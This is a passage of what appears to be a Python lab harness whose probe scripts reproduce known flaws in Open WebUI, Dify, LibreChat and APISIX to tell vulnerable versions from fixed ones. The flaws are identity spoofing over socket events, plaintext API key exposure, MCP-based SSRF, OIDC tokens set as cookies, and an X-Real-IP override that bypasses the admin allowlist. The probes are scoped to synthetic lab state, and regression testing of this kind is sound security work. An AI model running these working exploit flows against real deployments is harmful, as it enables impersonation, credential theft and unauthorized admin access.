        RESULT.setdefault("requestErrors", []).append(f"{method} {path}: {exc}"[:80])
        return 0, {}


status, body = request(
    "POST", "/api/v1/auths/signup",
    data={"name": "oa-lab-admin", "email": ADMIN_EMAIL, "password": ADMIN_PASSWORD},
)
status, body = request(
    "POST", "/api/v1/auths/signin",
    data={"email": ADMIN_EMAIL, "password": ADMIN_PASSWORD},
)
admin_token = body.get("token", "") if isinstance(body, dict) else ""
RESULT["adminToken"] = bool(admin_token)
if not admin_token:
    print(json.dumps(RESULT))
    raise SystemExit(0)

import socketio  # noqa: E402

captured = []
victim_client = socketio.Client()


@victim_client.on("ydoc:user:left")
def on_user_left(data):
    captured.append(data)


victim_client.connect(
    BASE, auth={"token": admin_token},
    transports=["websocket"], socketio_path="/ws/socket.io", wait_timeout=15,
)
victim_client.emit("user-join", {"auth": {"token": admin_token}})
time.sleep(1)
victim_client.emit("ydoc:document:join", {"document_id": DOC})
time.sleep(1)
RESULT["victimJoined"] = True

attacker_client = socketio.Client()
attacker_client.connect(
    BASE, transports=["websocket"], socketio_path="/ws/socket.io", wait_timeout=15,
)
RESULT["attackerConnected"] = True
time.sleep(1)
attacker_client.emit(
    "ydoc:document:leave", {"document_id": DOC, "user_id": FORGED_ID}
)
deadline = time.time() + 6
while not captured and time.time() < deadline:
    time.sleep(0.3)

RESULT["broadcastCaptured"] = bool(captured)
if captured:
    payload = captured[0]
    RESULT["capturedUserId"] = str(payload.get("user_id", ""))[:60]
    RESULT["forgedIdentityBroadcast"] = payload.get("user_id") == FORGED_ID

for client in (victim_client, attacker_client):
    try:
        client.disconnect()
    except Exception:
        pass

print(json.dumps(RESULT, sort_keys=True))
"""


@register("open_webui_ydoc_identity_spoofing_v1", operations=("probe_forged_identity_broadcast",))
def open_webui_ydoc_identity_spoofing(context: ExecutionContext) -> ExecutionResult:
    """GitHub PR #25763: ydoc presence broadcasts must carry the authenticated id."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://open-webui:8080",
        "adminEmail": str(data.get("adminEmail") or ""),
        "adminPassword": str(data.get("adminPassword") or ""),
        "documentId": str(data.get("documentId") or ""),
        "forgedUserId": str(data.get("forgedUserId") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not all(payload[key] for key in ("adminEmail", "adminPassword", "documentId", "forgedUserId")):
        raise ExecutorFailure("fixture.data is incomplete for the ydoc spoofing probe")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        OPEN_WEBUI_YDOC_SPOOFING_PROBE,
        payload,
    )
    if not result.get("adminToken"):
        raise ExecutorFailure(f"admin signup/signin failed: {result}")
    return ExecutionResult(
        observables={
            "forged_identity_broadcast": "true" if result.get("forgedIdentityBroadcast") else "false",
            "broadcast_reached_document_room": "true" if result.get("broadcastCaptured") else "false",
        },
        notes=(
            f"an unauthenticated socket emitted ydoc:document:leave with a forged "
            f"user_id into the document room of an authenticated session; "
            f"captured broadcast user_id: {result.get('capturedUserId')}",
            "the broadcast is read by the probe's own listening socket in the same "
            "document room; no other user's session is touched",
            "both sockets disconnect after the observation; no durable product "
            "state is created",
        ),
        scenario_state_removed=True,
    )


# Runs inside the integration container (python-socketio is part of the
# service's own dependency set). Same fix family as the leave handler
# (GitHub PR #25763, open-webui 0.10.0): 0.9.6's `ydoc:awareness:update`
# handler broadcasts a CLIENT-SUPPLIED user_id and an arbitrary update blob to
# every OTHER participant of the document room (skip_sid) — an unauthenticated
# socket can spoof any identity in the live-cursor presence stream; 0.10.0
# requires an authenticated session before broadcasting. Distinct handler and
# user-facing surface from the leave broadcast (the awareness stream reaches
# other participants only, never the emitter).
OPEN_WEBUI_YDOC_AWARENESS_PROBE = r"""
import json, os, time, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = str(spec["baseUrl"])
ADMIN_EMAIL = str(spec["adminEmail"])
ADMIN_PASSWORD = str(spec["adminPassword"])
DOC = str(spec["documentId"])
FORGED_ID = str(spec["forgedUserId"])
MARKER = str(spec["marker"])

RESULT = {}


def request(method, path, *, token=None, data=None):
    headers = {"Content-Type": "application/json"}
    body = json.dumps(data).encode() if data is not None else None
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=15) as response:
            return response.status, json.loads(response.read().decode())
    except Exception as exc:  # noqa: BLE001
        RESULT.setdefault("requestErrors", []).append(f"{method} {path}: {exc}"[:80])
        return 0, {}


status, body = request(
    "POST", "/api/v1/auths/signup",
    data={"name": "oa-lab-admin", "email": ADMIN_EMAIL, "password": ADMIN_PASSWORD},
)
status, body = request(
    "POST", "/api/v1/auths/signin",
    data={"email": ADMIN_EMAIL, "password": ADMIN_PASSWORD},
)
admin_token = body.get("token", "") if isinstance(body, dict) else ""
RESULT["adminToken"] = bool(admin_token)
if not admin_token:
    print(json.dumps(RESULT))
    raise SystemExit(0)

import socketio  # noqa: E402

captured = []
victim_client = socketio.Client()


@victim_client.on("ydoc:awareness:update")
def on_awareness(data):
    captured.append(data)


victim_client.connect(
    BASE, auth={"token": admin_token},
    transports=["websocket"], socketio_path="/ws/socket.io", wait_timeout=15,
)
victim_client.emit("user-join", {"auth": {"token": admin_token}})
time.sleep(1)
victim_client.emit("ydoc:document:join", {"document_id": DOC})
time.sleep(1)
RESULT["victimJoined"] = True

attacker_client = socketio.Client()
attacker_client.connect(
    BASE, transports=["websocket"], socketio_path="/ws/socket.io", wait_timeout=15,
)
RESULT["attackerConnected"] = True
time.sleep(1)
attacker_client.emit(
    "ydoc:awareness:update",
    {"document_id": DOC, "user_id": FORGED_ID, "update": MARKER},
)
deadline = time.time() + 6
while not captured and time.time() < deadline:
    time.sleep(0.3)

RESULT["broadcastCaptured"] = bool(captured)
if captured:
    payload = captured[0]
    RESULT["capturedUserId"] = str(payload.get("user_id", ""))[:60]
    RESULT["capturedMarker"] = MARKER in json.dumps(payload)
    RESULT["forgedIdentityBroadcast"] = payload.get("user_id") == FORGED_ID

for client in (victim_client, attacker_client):
    try:
        client.disconnect()
    except Exception:
        pass

print(json.dumps(RESULT, sort_keys=True))
"""


@register("open_webui_ydoc_awareness_spoofing_v1", operations=("probe_awareness_spoofing",))
def open_webui_ydoc_awareness_spoofing(context: ExecutionContext) -> ExecutionResult:
    """GitHub PR #25763: awareness broadcasts must carry the authenticated id."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://open-webui:8080",
        "adminEmail": str(data.get("adminEmail") or ""),
        "adminPassword": str(data.get("adminPassword") or ""),
        "documentId": str(data.get("documentId") or ""),
        "forgedUserId": str(data.get("forgedUserId") or ""),
        "marker": str(data.get("marker") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not all(payload[key] for key in ("adminEmail", "adminPassword", "documentId", "forgedUserId", "marker")):
        raise ExecutorFailure("fixture.data is incomplete for the awareness spoofing probe")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        OPEN_WEBUI_YDOC_AWARENESS_PROBE,
        payload,
    )
    if not result.get("adminToken"):
        raise ExecutorFailure(f"admin signup/signin failed: {result}")
    return ExecutionResult(
        observables={
            "forged_awareness_broadcast": "true" if result.get("forgedIdentityBroadcast") else "false",
            "marker_blob_broadcast": "true" if result.get("capturedMarker") else "false",
        },
        notes=(
            f"an unauthenticated socket emitted ydoc:awareness:update with a forged "
            f"user_id and a synthetic marker blob; captured broadcast user_id: "
            f"{result.get('capturedUserId')}",
            "the broadcast is read by the probe's own listening socket in the same "
            "document room; the emitter never receives its own awareness broadcast "
            "(skip_sid) and no other user's session is touched",
            "both sockets disconnect after the observation; no durable product "
            "state is created",
        ),
        scenario_state_removed=True,
    )


# Runs inside the integration container. Drives the Dify console API through
# the product's own flows: first-run setup, login (cookie session + CSRF
# header), plugin package upload and install through the plugin daemon,
# custom-model credential creation validated against a probe-local fake
# OpenAI-compatible endpoint, then the discriminating provider-list read.
# Everything created here (admin account, plugin, credential) lives in the
# per-run database/plugin-storage volumes and is best-effort removed through
# the console API before the probe exits.
# The pinned upstream plugin package (langgenius/openai_api_compatible v0.0.25,
# the exact version the advisory PoC installs), stored under
# deploy/config/dify/ and served into the integration container as a
# deployment asset; the probe refuses to upload a tampered package.
DIFY_PLUGIN_PACKAGE_SHA256 = "203e45185884b94ad4012b257da661e144765ac18e602f29586e4bb71d226014"

DIFY_PROVIDER_CREDENTIAL_PROBE = r"""
import hashlib, http.cookiejar, json, os, threading, time, urllib.error, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

BASE = "http://dify:5001"
spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
PROVIDER = spec["provider"]
EMAIL = spec["adminEmail"]
PASSWORD = spec["adminPassword"]
MODEL = spec["modelName"]
MARKER = spec["apiKeyMarker"]
FAKE_URL = spec["fakeEndpointUrl"]
deadline = time.time() + int(spec["timeoutSeconds"])
RESULT = {}


class FakeOpenAIHandler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _json(self, payload):
        body = json.dumps(payload).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self._json({"object": "list", "data": [
            {"id": MODEL, "object": "model", "created": 1700000000, "owned_by": "oa-lab"}
        ]})

    def do_POST(self):
        self._json({
            "id": "chatcmpl-oalab", "object": "chat.completion", "created": 1700000000,
            "model": MODEL,
            "choices": [{"index": 0, "message": {"role": "assistant", "content": "oa-lab-ok"},
                         "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
        })


server = ThreadingHTTPServer(("0.0.0.0", int(spec["listenerPort"])), FakeOpenAIHandler)
threading.Thread(target=server.serve_forever, daemon=True).start()
RESULT["fakeOpenaiListening"] = True

package = open(spec["packagePath"], "rb").read()
RESULT["packageDigestMatch"] = hashlib.sha256(package).hexdigest() == spec["packageSha256"]

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def csrf_token():
    for cookie in jar:
        if cookie.name == "csrf_token":
            return cookie.value
    return None


def call(method, path, body=None, raw=None, headers=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    merged = {"Content-Type": "application/json"}
    if raw is not None:
        merged["Content-Type"] = "application/octet-stream"
    merged.update(headers or {})
    token = csrf_token()
    if token:
        # dify validates the CSRF token for every authenticated request,
        # including GETs (libs/login.py runs check_csrf_token unconditionally)
        merged["X-CSRF-Token"] = token
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=merged)
    try:
        with opener.open(req, timeout=60) as response:
            return response.status, response.read(262144).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(262144).decode("utf-8", "replace")
    except Exception as error:  # noqa: BLE001
        return 0, str(error)[:200]


def find_value(obj, key):
    if isinstance(obj, dict):
        if isinstance(obj.get(key), str) and obj[key]:
            return obj[key]
        for value in obj.values():
            found = find_value(value, key)
            if found:
                return found
    elif isinstance(obj, list):
        for value in obj:
            found = find_value(value, key)
            if found:
                return found
    return None


while time.time() < deadline:
    status, _ = call("GET", "/health")
    if status == 200:
        RESULT["apiHealthy"] = True
        break
    time.sleep(3)
else:
    RESULT["apiHealthy"] = False
    print(json.dumps(RESULT))
    raise SystemExit(0)

status, body = call("GET", "/console/api/setup")
try:
    step = json.loads(body).get("step")
except Exception:  # noqa: BLE001
    step = None
RESULT["setupAlreadyFinished"] = step == "finished"
if step != "finished":
    status, body = call(
        "POST", "/console/api/setup",
        {"email": EMAIL, "name": "oa-lab-admin", "password": PASSWORD},
    )
    RESULT["setupStatus"] = status
    if status not in (200, 201):
        RESULT["setupBody"] = body[:200]
        print(json.dumps(RESULT))
        raise SystemExit(0)

status, body = call("POST", "/console/api/login", {"email": EMAIL, "password": PASSWORD})
RESULT["loginStatus"] = status
if status != 200:
    RESULT["loginBody"] = body[:200]
    print(json.dumps(RESULT))
    raise SystemExit(0)

boundary = "----oa-lab-dify-pkg"
part = (
    f'--{boundary}\r\nContent-Disposition: form-data; name="pkg"; '
    f'filename="openai_api_compatible.difypkg"\r\n'
    f"Content-Type: application/octet-stream\r\n\r\n"
).encode() + package + f"\r\n--{boundary}--\r\n".encode()
status, body = call(
    "POST", "/console/api/workspaces/current/plugin/upload/pkg", raw=part,
    headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
)
RESULT["uploadStatus"] = status
if status not in (200, 201):
    RESULT["uploadBody"] = body[:200]
    print(json.dumps(RESULT))
    raise SystemExit(0)
identifier = find_value(json.loads(body), "unique_identifier")
RESULT["pluginIdentifierFound"] = bool(identifier)
if not identifier:
    print(json.dumps(RESULT))
    raise SystemExit(0)

status, body = call(
    "POST", "/console/api/workspaces/current/plugin/install/pkg",
    {"plugin_unique_identifiers": [identifier]},
)
RESULT["installStatus"] = status

# the credential create succeeding IS the completion signal: it requires the
# plugin installed, active, and answering validation calls (the plugin's
# environment build runs asynchronously during this wait)
RESULT["credentialStatus"] = 0
credential_started = time.time()
while time.time() < deadline:
    status, body = call(
        "POST",
        f"/console/api/workspaces/current/model-providers/{PROVIDER}/models/credentials",
        {"model": MODEL, "model_type": "llm",
         "credentials": {"api_key": MARKER, "endpoint_url": FAKE_URL,
                         "context_size": "4096", "mode": "chat"},
         "name": "oa-lab-cred"},
    )
    RESULT["credentialStatus"] = status
    if status in (200, 201):
        break
    RESULT["credentialBody"] = body[:300]
    time.sleep(10)
RESULT["installWaitSeconds"] = int(time.time() - credential_started)

status, body = call(
    "GET", "/console/api/workspaces/current/model-providers?page=1&limit=100",
)
RESULT["listStatus"] = status
providers = json.loads(body or "{}").get("data", [])
RESULT["providerCount"] = len(providers)
if not providers:
    RESULT["listExcerpt"] = body[:300]
entry = next((p for p in providers if p.get("provider") == PROVIDER), None)
models = (entry or {}).get("custom_configuration", {}).get("custom_models") or []
target = next((m for m in models if m.get("model") == MODEL), None)
credentials = (target or {}).get("credentials") or {}
RESULT["customModelPresent"] = target is not None
RESULT["credentialsPayloadPresent"] = bool(credentials)
RESULT["plaintextApiKeyExposed"] = credentials.get("api_key") == MARKER
RESULT["apiKeyPreview"] = str(credentials.get("api_key"))[:12]
credential_id = (target or {}).get("current_credential_id")

# best-effort product-API cleanup: the state otherwise lives only in the
# per-run database and plugin-storage volumes
removed = True
if credential_id:
    status, _ = call(
        "DELETE",
        f"/console/api/workspaces/current/model-providers/{PROVIDER}/models/credentials",
        {"model": MODEL, "model_type": "llm", "credential_id": credential_id},
    )
    removed = removed and status in (200, 204)
status, body = call(
    "POST", "/console/api/workspaces/current/plugin/list/installations/ids", {},
)
installation_id = find_value(json.loads(body or "{}"), "plugin_installation_id")
if installation_id:
    status, _ = call(
        "POST", "/console/api/workspaces/current/plugin/uninstall",
        {"plugin_installation_id": installation_id},
    )
    removed = removed and status in (200, 204)
RESULT["syntheticStateRemoved"] = removed

print(json.dumps(RESULT, sort_keys=True))
"""


@register("dify_provider_credential_scope_v1", operations=("probe_credential_scope",))
def dify_provider_credential_scope(context: ExecutionContext) -> ExecutionResult:
    """CVE-2025-67732: the provider list must not return plaintext api keys."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "provider": "langgenius/openai_api_compatible/openai_api_compatible",
        "adminEmail": str(data.get("adminEmail") or ""),
        "adminPassword": str(data.get("adminPassword") or ""),
        "modelName": str(data.get("modelName") or ""),
        "apiKeyMarker": str(data.get("apiKeyMarker") or ""),
        "packagePath": "/etc/oa/dify/openai_api_compatible_0.0.25.difypkg",
        "packageSha256": DIFY_PLUGIN_PACKAGE_SHA256,
        "fakeEndpointUrl": "http://integration:18999/v1",
        "listenerPort": int(data.get("listenerPort") or 18999),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not all(payload[key] for key in ("adminEmail", "adminPassword", "modelName", "apiKeyMarker")):
        raise ExecutorFailure("fixture.data is incomplete for the provider credential probe")
    if not payload["timeoutSeconds"] or payload["timeoutSeconds"] < 60:
        raise ExecutorFailure("scenario timeout is too small for the plugin install flow")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        DIFY_PROVIDER_CREDENTIAL_PROBE,
        payload,
    )
    if not result.get("apiHealthy"):
        raise ExecutorFailure(f"dify console never became ready: {result}")
    if result.get("loginStatus") != 200:
        raise ExecutorFailure(f"console setup/login failed: {result}")
    if not result.get("packageDigestMatch"):
        raise ExecutorFailure("the pinned plugin package digest does not match")
    if result.get("credentialStatus") not in (200, 201):
        raise ExecutorFailure(
            f"plugin install + custom-model credential did not succeed "
            f"(upload={result.get('uploadStatus')} credentialStatus="
            f"{result.get('credentialStatus')}): {result.get('credentialBody')}"
        )
    if not result.get("customModelPresent"):
        raise ExecutorFailure(
            f"custom model was not configured: credentialStatus={result.get('credentialStatus')} "
            f"listStatus={result.get('listStatus')} providerCount={result.get('providerCount')} "
            f"listExcerpt={result.get('listExcerpt')} body={result.get('credentialBody')}"
        )
    return ExecutionResult(
        observables={
            "plaintext_api_key_exposed": (
                "true" if result.get("plaintextApiKeyExposed") else "false"
            ),
            "credentials_payload_present": (
                "true" if result.get("credentialsPayloadPresent") else "false"
            ),
            "custom_model_configured": (
                "true" if result.get("customModelPresent") else "false"
            ),
        },
        notes=(
            f"synthetic api key marker returned to a login-only console read; "
            f"returned value preview: {result.get('apiKeyPreview')}",
            "the api key was configured through the product's own plugin "
            "install + credential flows and validated against the probe's "
            "own fake OpenAI-compatible listener; the marker value never "
            "leaves the lab",
            "synthetic state is removed through the console API when possible "
            "and otherwise lives only in the per-run database/plugin-storage "
            "volumes",
        ),
        scenario_state_removed=bool(result.get("syntheticStateRemoved")),
    )


# Runs inside the integration container. Drives the product's own MCP server
# creation API with an SSE-type server whose URL is the probe container's own
# literal private address. On 0.8.2-rc1 the creation-time inspection connects
# to the URL with no domain validation, so the internal target is dialed; the
# rc2 fix validates the domain (private ranges blocked) before connecting and
# refuses the creation with MCP_DOMAIN_NOT_ALLOWED. The synthetic user lives
# only in the per-run MongoDB volume; no MCP server is created on either
# channel (the listener is not a real MCP server).
LIBRECHAT_MCP_SSRF_PROBE = r"""
import json, os, socket, threading, time, urllib.error, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

BASE = "http://librechat:3080"
LISTEN_PORT = int(json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])["listenerPort"])
PASSWORD = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])["userPassword"]
deadline = time.time() + int(json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])["timeoutSeconds"])
RESULT = {"listenerRequests": 0}


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _answer(self):
        RESULT["listenerRequests"] += 1
        RESULT["lastListenerPath"] = self.path[:60]
        body = b"oa-lab-not-an-mcp-server"
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = _answer
    do_POST = _answer


def start_listener():
    server = ThreadingHTTPServer(("0.0.0.0", LISTEN_PORT), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()


def self_ip():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect(("librechat", 3080))
        return sock.getsockname()[0]
    finally:
        sock.close()


def call(method, path, data=None, token=None):
    body = json.dumps(data).encode() if data is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    request = urllib.request.Request(BASE + path, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=30) as response:
            return response.status, response.read(262144).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(262144).decode("utf-8", "replace")
    except Exception as error:  # noqa: BLE001
        return 0, str(error)[:200]


start_listener()

while time.time() < deadline - 30:
    status, _ = call("GET", "/")
    if status == 200:
        RESULT["librechatReady"] = True
        break
    time.sleep(3)
else:
    RESULT["librechatReady"] = False
    print(json.dumps(RESULT))
    raise SystemExit(0)

email = "oalab-user@synthetic-lab.invalid"
status, body = call("POST", "/api/auth/register", {
    "name": "OA Lab User", "username": "oalab_user",
    "email": email, "password": PASSWORD, "confirm_password": PASSWORD,
})
token = ""
try:
    token = (json.loads(body) or {}).get("token", "")
except json.JSONDecodeError:
    token = ""
if not token:
    status, body = call("POST", "/api/auth/login", {"email": email, "password": PASSWORD})
    try:
        token = (json.loads(body) or {}).get("token", "")
    except json.JSONDecodeError:
        token = ""
RESULT["tokenObtained"] = bool(token)
if not token:
    RESULT["authBody"] = body[:200]
    print(json.dumps(RESULT))
    raise SystemExit(0)

config = {
    "type": "sse",
    "url": "http://%s:%d/mcp" % (self_ip(), LISTEN_PORT),
    "title": "oa lab mcp",
}
create_status, create_body = call("POST", "/api/mcp/servers", {"config": config}, token=token)
RESULT["createStatus"] = create_status
RESULT["createExcerpt"] = create_body[:250]
RESULT["domainRefused"] = "MCP_DOMAIN_NOT_ALLOWED" in create_body
RESULT["inspectionFailed"] = "MCP_INSPECTION_FAILED" in create_body
time.sleep(5)
RESULT["internalMcpConnectionObserved"] = RESULT["listenerRequests"] > 0

print(json.dumps(RESULT, sort_keys=True))
"""


@register("librechat_mcp_ssrf_egress_v1", operations=("probe_mcp_ssrf_egress",))
def librechat_mcp_ssrf_egress(context: ExecutionContext) -> ExecutionResult:
    """GitHub PR #11234: MCP creation must refuse SSRF-prone internal targets."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "userPassword": str(data.get("userPassword") or ""),
        "listenerPort": int(data.get("listenerPort") or 18999),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
    }
    if not payload["userPassword"]:
        raise ExecutorFailure("fixture.data.userPassword is required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        LIBRECHAT_MCP_SSRF_PROBE,
        payload,
    )
    if not result.get("librechatReady"):
        raise ExecutorFailure(f"librechat never became ready: {result}")
    if not result.get("tokenObtained"):
        raise ExecutorFailure(f"synthetic user registration failed: {result}")
    return ExecutionResult(
        observables={
            "internal_mcp_connection_observed": (
                "true" if result.get("internalMcpConnectionObserved") else "false"
            ),
            "creation_refused": "true" if result.get("createStatus") in (400, 403) else "false",
            "domain_check_rejected": "true" if result.get("domainRefused") else "false",
        },
        notes=(
            f"the MCP server config pointed at the probe container's own "
            f"literal private address; creation answered "
            f"{result.get('createStatus')}: {result.get('createExcerpt')}",
            "the internal target is the probe's own lab listener; no real "
            "internal service is contacted and no data is exfiltrated",
            "no MCP server is persisted on either channel (the listener is "
            "not a real MCP server); the synthetic user lives only in the "
            "per-run MongoDB volume",
        ),
        scenario_state_removed=True,
    )


# Runs inside the integration container. Drives the product's own OpenID SSO
# login (the profile-local keycloak realm's synthetic demo user) and inspects
# the Set-Cookie headers of the librechat OIDC callback response: with
# OPENID_REUSE_TOKENS enabled, 0.8.2-rc1 hands the OpenID access/refresh
# tokens to the browser as cookies, while 0.8.2-rc2 (PR #11236) keeps them in
# the server-side session. The synthetic identities live in the per-run
# mongo/keycloak volumes.
LIBRECHAT_OIDC_COOKIE_PROBE = r"""
import html as html_module
import http.cookiejar
import json
import os
import re
import ssl
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = spec["baseUrl"]
ISSUER = spec["issuer"]
USER = spec["keycloakUser"]
PASSWORD = spec["keycloakPassword"]
deadline = time.time() + int(spec["timeoutSeconds"])
RESULT = {}

context = ssl.create_default_context(cafile=spec["caFile"])
jar = http.cookiejar.CookieJar()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


opener = urllib.request.build_opener(
    urllib.request.HTTPSHandler(context=context), urllib.request.HTTPCookieProcessor(jar)
)
no_redir = urllib.request.build_opener(
    urllib.request.HTTPSHandler(context=context), urllib.request.HTTPCookieProcessor(jar), NoRedirect()
)


def call(url, data=None):
    body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else None
    request = urllib.request.Request(
        url, data=body, method="POST" if body is not None else "GET"
    )
    try:
        with no_redir.open(request, timeout=25) as response:
            return (
                response.status,
                response.read(262144).decode("utf-8", "replace"),
                response.headers.get_all("Set-Cookie") or [],
                response.headers.get("Location"),
            )
    except urllib.error.HTTPError as error:
        return (
            error.code,
            error.read(262144).decode("utf-8", "replace"),
            error.headers.get_all("Set-Cookie") or [],
            error.headers.get("Location"),
        )


def hop(url, data=None, hops=12):
    # chase the redirect chain, collecting Set-Cookie from every hop; stops
    # after the librechat OIDC callback response (the one that carries the
    # token cookies on the vulnerable channel)
    all_cookies = []
    status, body = 0, ""
    for _ in range(hops):
        status, body, set_cookies, location = call(url, data=data)
        all_cookies.extend(set_cookies)
        if "/oauth/openid/callback" in url:
            return status, body, all_cookies
        if status in (301, 302, 303, 307) and location:
            if location.startswith("/"):
                location = "/".join(url.split("/")[:3]) + location
            url = location
            data = None
            continue
        return status, body, all_cookies
    return status, body, all_cookies


while time.time() < deadline - 45:
    try:
        with opener.open(ISSUER + "/.well-known/openid-configuration", timeout=8) as r:
            if r.status == 200:
                RESULT["issuerReady"] = True
                break
    except Exception:
        pass
    time.sleep(3)
while time.time() < deadline - 30:
    status, _b, _c, _l = call(BASE + "/")
    if status == 200:
        RESULT["librechatReady"] = True
        break
    time.sleep(3)
if not RESULT.get("librechatReady"):
    print(json.dumps(RESULT))
    raise SystemExit(0)

_s, _b, _c, authorize_url = call(BASE + "/oauth/openid")
RESULT["authorizeUrl"] = bool(authorize_url)
if not authorize_url:
    print(json.dumps(RESULT))
    raise SystemExit(0)

status, body, _ = hop(authorize_url)
match = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]+)"', body)
if not match:
    match = re.search(r'<form[^>]*action="([^"]+)"[^>]*>', body)
action = html_module.unescape(match.group(1)) if match else None
RESULT["loginForm"] = bool(action)
if not action:
    RESULT["authorizeBody"] = body[:200]
    print(json.dumps(RESULT))
    raise SystemExit(0)

status, body, set_cookies = hop(
    action,
    data={"username": USER, "password": PASSWORD, "credentialId": ""},
)
joined = "\n".join(set_cookies)
RESULT["cookieNames"] = sorted({c.split(";")[0].split("=")[0] for c in set_cookies})
RESULT["openidAccessTokenCookie"] = "openid_access_token=" in joined
RESULT["refreshTokenCookie"] = "refreshToken=" in joined
RESULT["callbackStatus"] = status

print(json.dumps(RESULT, sort_keys=True))
"""


@register("librechat_oidc_cookie_tokens_v1", operations=("probe_oidc_cookie_tokens",))
def librechat_oidc_cookie_tokens(context: ExecutionContext) -> ExecutionResult:
    """PR #11236: OpenID tokens must stay in the server-side session."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://librechat:3080",
        "issuer": "https://librechat-keycloak:8443/realms/oa",
        "keycloakUser": str(data.get("keycloakUser") or ""),
        "keycloakPassword": str(data.get("keycloakPassword") or ""),
        "caFile": "/etc/oa/librechat-certs/lab-ca.crt",
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not payload["keycloakUser"] or not payload["keycloakPassword"]:
        raise ExecutorFailure("fixture.data.keycloakUser and keycloakPassword are required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        LIBRECHAT_OIDC_COOKIE_PROBE,
        payload,
    )
    if not result.get("issuerReady"):
        raise ExecutorFailure(f"keycloak issuer discovery never became reachable: {result}")
    if not result.get("librechatReady"):
        raise ExecutorFailure(f"librechat never became ready: {result}")
    if not result.get("authorizeUrl"):
        raise ExecutorFailure(f"the openid login flow did not start: {result}")
    if not result.get("loginForm"):
        raise ExecutorFailure(f"keycloak login form was not reached: {result}")
    return ExecutionResult(
        observables={
            "openid_access_token_cookie": (
                "true" if result.get("openidAccessTokenCookie") else "false"
            ),
            "openid_refresh_token_cookie": (
                "true" if result.get("refreshTokenCookie") else "false"
            ),
            "sso_login_completed": "true" if result.get("callbackStatus") else "false",
        },
        notes=(
            f"the SSO round trip completed with callback status "
            f"{result.get('callbackStatus')}; callback cookies: "
            f"{result.get('cookieNames')}",
            "with OPENID_REUSE_TOKENS (the product's documented flag for "
            "handing tokens to the login flow), 0.8.2-rc1 sets the OpenID "
            "access/refresh tokens as browser cookies on the callback "
            "response while 0.8.2-rc2 stores them in the server-side session "
            "and emits only non-secret flag cookies",
            "the tokens are the synthetic realm user's tokens issued by the "
            "profile-local keycloak; they never leave the per-run project",
        ),
        scenario_state_removed=True,
    )


# Runs inside the integration container. The Admin API IP allowlist only
# admits 127.0.0.1, so the probe network is refused outright (control). A
# batch-requests pipeline item carrying a client-supplied X-Real-IP: 127.0.0.1
# override makes the vulnerable 2.12.0 dispatch the sub-request as loopback
# and hand the admin route listing back to the probe; 2.12.1's fix
# (commit 48e8a1ee) lowercases the configured real-ip header so the override
# is replaced deterministically and every attempt is refused. Several
# harmless filler headers are rotated because the header emission layout
# decides which of the duplicate X-Real-IP headers nginx honours on the
# vulnerable channel. Read-only: the probe only reads the admin route listing
# and creates no product state.
APISIX_BATCH_ACCESS_PROBE = r"""
import json, os, time, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
DATA = "http://apisix:9080"
KEY = spec["adminKey"]
deadline = time.time() + int(spec["timeoutSeconds"])
obs = {}


def call(method, url, data=None, headers=None):
    body = json.dumps(data).encode() if data is not None else None
    request = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
